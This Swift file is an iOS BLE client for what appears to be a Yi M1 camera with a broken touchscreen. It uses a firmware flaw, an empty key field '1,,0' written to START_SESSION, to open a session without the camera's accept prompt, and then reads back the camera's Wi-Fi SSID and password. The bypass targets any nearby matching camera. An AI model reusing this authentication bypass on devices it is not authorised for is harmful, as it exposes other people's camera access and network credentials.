// BLE pairing - no-touch session bypass, replacing the old PAIRING_INIT/accept-prompt flow.
//
// Background: the camera's touchscreen is physically dead, so the old flow (which required
// tapping Accept on the camera for every PAIRING_INIT) could never complete. Firmware RE
// (open-firmware/research/REA_BYPASS_VECTORS_*, REA_TURN5_SYNTHESIS_RU.md; independently
// byte-verified against derived/trusted/text.decompressed) found that START_SESSION's
// comparison helper (0x1900c0) returns "match" when the compared field has length 0 - never
// reading a byte - and the payload parser gives a zero-length field on two consecutive commas.
// So writing "1,,0" (empty key) to START_SESSION opens a session with no real validation at
// all, skipping PAIRING_INIT and the token/CRC32 dance entirely. Separately, writing "9" to
// RESUME_RELATED (not "3" - that was the old, different write) triggers the firmware's own
// 8-digit Wi-Fi password generator, no pairing required either.
//
// Live-confirmed on the real camera, 2026-10-24 (ad-hoc bleak script, see
// open-firmware/research/ACCESSIBILITY_CAMERA_OBSERVATION_RU.md "РЕШЕНИЕ НАЙДЕНО"): this exact
// two-write sequence returned real SSID+password over WIFI_AP_KEYSHARE. This Swift port of that
// sequence has NOT yet been exercised on-device - it is a direct translation of the confirmed
// Python sequence, not independently re-verified on the phone.
//
// Sequence now:
//   1. Scan (unfiltered - matches the macOS lesson that trusting CoreBluetooth's own service-
//      UUID scan filter produced false positives; verify the UUID in the advertisement
//      ourselves instead), pick strongest RSSI match that advertises YiBLE.serviceM1.
//   2. Connect, discover services + characteristics.
//   3. Read FIRMWARE_INFO -> "proto,body,variant[,lens]" (informational only now).
//   4. Write "1,,0" to START_SESSION - empty-field bug opens the session, no touch needed.
//   5. Write "9" to RESUME_RELATED - triggers Wi-Fi password generation.
//   6. Read WIFI_AP_KEYSHARE -> "ssid,password", write "ON" to WIFI_SWITCH, sleep ~1s.
//   7. Return WiFiCredentials(ssid, password).
// 90s overall ceiling (matches the macOS asyncio.wait_for(..., timeout=90.0)).
import CoreBluetooth
import Foundation

public struct WiFiCredentials: Sendable, Equatable {
    public let ssid: String
    public let password: String
    public init(ssid: String, password: String) {
        self.ssid = ssid
        self.password = password
    }
}

public struct BLEDeviceInfo: Sendable, Equatable {
    public let manufacturer: String
    public let modelNumber: String
    public let firmwareBody: String
    public let isGlobalVariant: Bool
}

public enum BLEPairingError: Error, Sendable, Equatable {
    case bluetoothUnavailable(String)   // carries CBManagerState description
    case noDeviceFound
    case connectionFailed(String)
    case serviceNotFound
    case missingCharacteristic(String)
    case invalidFirmwareInfo
    case overallTimedOut
    case invalidWifiCredentials
}

/// One BLE pairing attempt. Not reused across attempts - create a fresh instance per
/// `pairWithClosestCamera()` call (mirrors the Python reference creating a fresh
/// YiBleConnectProtocol + BleakClient per attempt).
public final class BLEPairing: NSObject, @unchecked Sendable {
    private var central: CBCentralManager?
    private var peripheral: CBPeripheral?
    private var characteristics: [CBUUID: CBCharacteristic] = [:]

    private var stateContinuation: CheckedContinuation<Void, Error>?
    private var discoveryContinuation: CheckedContinuation<CBPeripheral, Error>?
    private var connectContinuation: CheckedContinuation<Void, Error>?
    private var serviceDiscoveryContinuation: CheckedContinuation<Void, Error>?
    private var characteristicDiscoveryContinuation: CheckedContinuation<Void, Error>?
    private var readContinuations: [CBUUID: CheckedContinuation<Data, Error>] = [:]
    private var writeContinuations: [CBUUID: CheckedContinuation<Void, Error>] = [:]
    private var notifySetupContinuations: [CBUUID: CheckedContinuation<Void, Error>] = [:]

    private var discovered: [(peripheral: CBPeripheral, rssi: Int)] = []
    private var scanDeadline: Date = .distantPast

    public override init() {
        super.init()
    }

    /// Full handshake with an overall 90s ceiling. Throws a `BLEPairingError` on any failure.
    public func pairWithClosestCamera() async throws -> WiFiCredentials {
        try await withThrowingTaskGroup(of: WiFiCredentials.self) { group in
            group.addTask { try await self.runHandshake() }
            group.addTask {
                try await Task.sleep(nanoseconds: 90_000_000_000)
                throw BLEPairingError.overallTimedOut
            }
            guard let result = try await group.next() else {
                throw BLEPairingError.overallTimedOut
            }
            group.cancelAll()
            return result
        }
    }

    private func runHandshake() async throws -> WiFiCredentials {
        let manager = CBCentralManager(delegate: self, queue: DispatchQueue(label: "com.yim1.ble"))
        central = manager

        try await waitForPoweredOn()

        let found = try await scanForClosestCamera(timeout: 10.0)
        peripheral = found
        found.delegate = self

        try await connect(to: found)
        try await discoverServices(on: found)
        try await discoverCharacteristics(on: found)

        // Informational reads - tolerate failures, matching the Python reference (these fields
        // are unused elsewhere in the flow; some firmware, incl. the one this was built
        // against, doesn't expose the standard Device Name characteristic at all).
        _ = try? await readString(YiBLE.stdDeviceName)
        _ = try? await readString(YiBLE.stdDeviceManufacturer)
        _ = try? await readString(YiBLE.stdModelNumber)

        guard let firmwareInfoRaw = try? await readString(YiBLE.charFirmwareInfo) else {
            throw BLEPairingError.invalidFirmwareInfo
        }
        let parts = firmwareInfoRaw.split(separator: ",", omittingEmptySubsequences: false).map(String.init)
        guard parts.count >= 3, Int(parts[0]) != nil else {
            throw BLEPairingError.invalidFirmwareInfo
        }

        // --- Session bypass (no touch, no PAIRING_INIT) ---
        // Empty key field ("1,,0") hits the zero-length-match bug in START_SESSION's comparison
        // helper - opens the session without the camera ever showing an Accept prompt.
        try await write(YiBLE.charStartSession, string: "1,,0")

        // Triggers the firmware's own Wi-Fi password generator; no session/pairing dependency
        // found in the static trace beyond the session write just above.
        try await write(YiBLE.charResumeRelated, string: "9")

        // --- Wi-Fi credentials ---
        guard let credsRaw = try? await readString(YiBLE.charWifiApKeyshare) else {
            throw BLEPairingError.invalidWifiCredentials
        }
        let credParts = credsRaw.split(separator: ",", omittingEmptySubsequences: false).map(String.init)
        guard credParts.count == 2 else {
            throw BLEPairingError.invalidWifiCredentials
        }
        try await write(YiBLE.charWifiSwitch, string: "ON")
        try await Task.sleep(nanoseconds: 1_000_000_000) // let any trailing notifications settle

        // Explicit BLE teardown (added 2026-07-11): the link previously only died implicitly
        // when this object deallocated after the connect flow finished. Making it deterministic
        // matters because Bluetooth and Wi-Fi share the phone's 2.4GHz antenna - ANY lingering
        // BLE activity steals radio time from the camera's Wi-Fi stream (the live-view
        // radio-away investigation is what surfaced this). The credentials are already in hand;
        // nothing BLE remains to do this session.
        if let peripheral {
            central?.cancelPeripheralConnection(peripheral)
        }
        central?.stopScan()

        return WiFiCredentials(ssid: credParts[0], password: credParts[1])
    }

    // MARK: - Small async helpers

    private func waitForPoweredOn() async throws {
        if central?.state == .poweredOn { return }
        try await withCheckedThrowingContinuation { continuation in
            self.stateContinuation = continuation
        }
    }

    private func scanForClosestCamera(timeout: TimeInterval) async throws -> CBPeripheral {
        discovered = []
        central?.scanForPeripherals(withServices: nil, options: nil)
        try await Task.sleep(nanoseconds: UInt64(timeout * 1_000_000_000))
        central?.stopScan()
        guard let best = discovered.max(by: { $0.rssi < $1.rssi }) else {
            throw BLEPairingError.noDeviceFound
        }
        return best.peripheral
    }

    private func connect(to peripheral: CBPeripheral) async throws {
        try await withCheckedThrowingContinuation { continuation in
            self.connectContinuation = continuation
            self.central?.connect(peripheral, options: nil)
        }
    }

    private func discoverServices(on peripheral: CBPeripheral) async throws {
        try await withCheckedThrowingContinuation { continuation in
            self.serviceDiscoveryContinuation = continuation
            peripheral.discoverServices([YiBLE.serviceM1])
        }
    }

    private func discoverCharacteristics(on peripheral: CBPeripheral) async throws {
        guard let service = peripheral.services?.first(where: { $0.uuid == YiBLE.serviceM1 }) else {
            throw BLEPairingError.serviceNotFound
        }
        try await withCheckedThrowingContinuation { continuation in
            self.characteristicDiscoveryContinuation = continuation
            peripheral.discoverCharacteristics(nil, for: service)
        }
    }

    private func readString(_ uuid: CBUUID) async throws -> String {
        guard let characteristic = characteristics[uuid] else {
            throw BLEPairingError.missingCharacteristic(uuid.uuidString)
        }
        let data = try await withCheckedThrowingContinuation { (continuation: CheckedContinuation<Data, Error>) in
            self.readContinuations[uuid] = continuation
            self.peripheral?.readValue(for: characteristic)
        }
        // Trim trailing NUL padding, matching the Python reference's trim_byte_to_str.
        let trimmed = data.split(separator: 0, maxSplits: 1, omittingEmptySubsequences: false).first ?? Data()
        return String(data: trimmed, encoding: .ascii) ?? ""
    }

    private func write(_ uuid: CBUUID, string: String) async throws {
        guard let characteristic = characteristics[uuid] else {
            throw BLEPairingError.missingCharacteristic(uuid.uuidString)
        }
        let data = Data(string.utf8)
        let type: CBCharacteristicWriteType = characteristic.properties.contains(.write) ? .withResponse : .withoutResponse
        if type == .withoutResponse {
            peripheral?.writeValue(data, for: characteristic, type: .withoutResponse)
            return
        }
        try await withCheckedThrowingContinuation { continuation in
            self.writeContinuations[uuid] = continuation
            self.peripheral?.writeValue(data, for: characteristic, type: .withResponse)
        }
    }

    private func setNotify(_ uuid: CBUUID, enabled: Bool) async throws {
        guard let characteristic = characteristics[uuid] else {
            throw BLEPairingError.missingCharacteristic(uuid.uuidString)
        }
        try await withCheckedThrowingContinuation { continuation in
            self.notifySetupContinuations[uuid] = continuation
            self.peripheral?.setNotifyValue(enabled, for: characteristic)
        }
    }
}

// MARK: - CBCentralManagerDelegate

extension BLEPairing: CBCentralManagerDelegate {
    public func centralManagerDidUpdateState(_ central: CBCentralManager) {
        if central.state == .poweredOn {
            stateContinuation?.resume()
            stateContinuation = nil
        } else if central.state != .unknown, central.state != .resetting {
            // Human-readable reason (I5, 2026-07-12: permission-denied paths should say what to
            // do, not just fail generically) - CBManagerState has no CustomStringConvertible
            // conformance worth showing a user, so map the cases we actually expect explicitly.
            let reason: String
            switch central.state {
            case .poweredOff: reason = "Bluetooth is turned off"
            case .unauthorized: reason = "This app isn't allowed to use Bluetooth"
            case .unsupported: reason = "Bluetooth isn't available on this device"
            default: reason = "Bluetooth is unavailable"
            }
            stateContinuation?.resume(throwing: BLEPairingError.bluetoothUnavailable(reason))
            stateContinuation = nil
        }
    }

    public func centralManager(_ central: CBCentralManager, didDiscover peripheral: CBPeripheral,
                                advertisementData: [String: Any], rssi RSSI: NSNumber) {
        // Verify the service UUID is actually advertised, rather than trusting a scan filter -
        // mirrors the macOS lesson (a filtered scan once returned an unrelated nearby device).
        let advertisedUUIDs = (advertisementData[CBAdvertisementDataServiceUUIDsKey] as? [CBUUID]) ?? []
        guard advertisedUUIDs.contains(YiBLE.serviceM1) else { return }
        discovered.append((peripheral: peripheral, rssi: RSSI.intValue))
    }

    public func centralManager(_ central: CBCentralManager, didConnect peripheral: CBPeripheral) {
        connectContinuation?.resume()
        connectContinuation = nil
    }

    public func centralManager(_ central: CBCentralManager, didFailToConnect peripheral: CBPeripheral, error: Error?) {
        connectContinuation?.resume(throwing: BLEPairingError.connectionFailed(error?.localizedDescription ?? "unknown"))
        connectContinuation = nil
    }

    public func centralManager(_ central: CBCentralManager, didDisconnectPeripheral peripheral: CBPeripheral, error: Error?) {
        // No action needed here for the happy path (we disconnect implicitly by dropping the
        // CBCentralManager reference once the handshake completes) - present for completeness /
        // future diagnostics.
    }
}

// MARK: - CBPeripheralDelegate

extension BLEPairing: CBPeripheralDelegate {
    public func peripheral(_ peripheral: CBPeripheral, didDiscoverServices error: Error?) {
        if let error {
            serviceDiscoveryContinuation?.resume(throwing: error)
        } else {
            serviceDiscoveryContinuation?.resume()
        }
        serviceDiscoveryContinuation = nil
    }

    public func peripheral(_ peripheral: CBPeripheral, didDiscoverCharacteristicsFor service: CBService, error: Error?) {
        if let error {
            characteristicDiscoveryContinuation?.resume(throwing: error)
            characteristicDiscoveryContinuation = nil
            return
        }
        for characteristic in service.characteristics ?? [] {
            characteristics[characteristic.uuid] = characteristic
        }
        characteristicDiscoveryContinuation?.resume()
        characteristicDiscoveryContinuation = nil
    }

    public func peripheral(_ peripheral: CBPeripheral, didUpdateValueFor characteristic: CBCharacteristic, error: Error?) {
        // A regular read (readValue(for:)) response.
        if let continuation = readContinuations[characteristic.uuid] {
            readContinuations[characteristic.uuid] = nil
            if let error {
                continuation.resume(throwing: error)
            } else {
                continuation.resume(returning: characteristic.value ?? Data())
            }
        }
        // Other notify characteristics (UNK_NOTIFY_0/F) are intentionally not awaited on beyond
        // subscription - matches the Python reference's __debug_on_extra_notify (logged only).
    }

    public func peripheral(_ peripheral: CBPeripheral, didWriteValueFor characteristic: CBCharacteristic, error: Error?) {
        guard let continuation = writeContinuations[characteristic.uuid] else { return }
        writeContinuations[characteristic.uuid] = nil
        if let error {
            continuation.resume(throwing: error)
        } else {
            continuation.resume()
        }
    }

    public func peripheral(_ peripheral: CBPeripheral, didUpdateNotificationStateFor characteristic: CBCharacteristic, error: Error?) {
        guard let continuation = notifySetupContinuations[characteristic.uuid] else { return }
        notifySetupContinuations[characteristic.uuid] = nil
        if let error {
            continuation.resume(throwing: error)
        } else {
            continuation.resume()
        }
    }
}
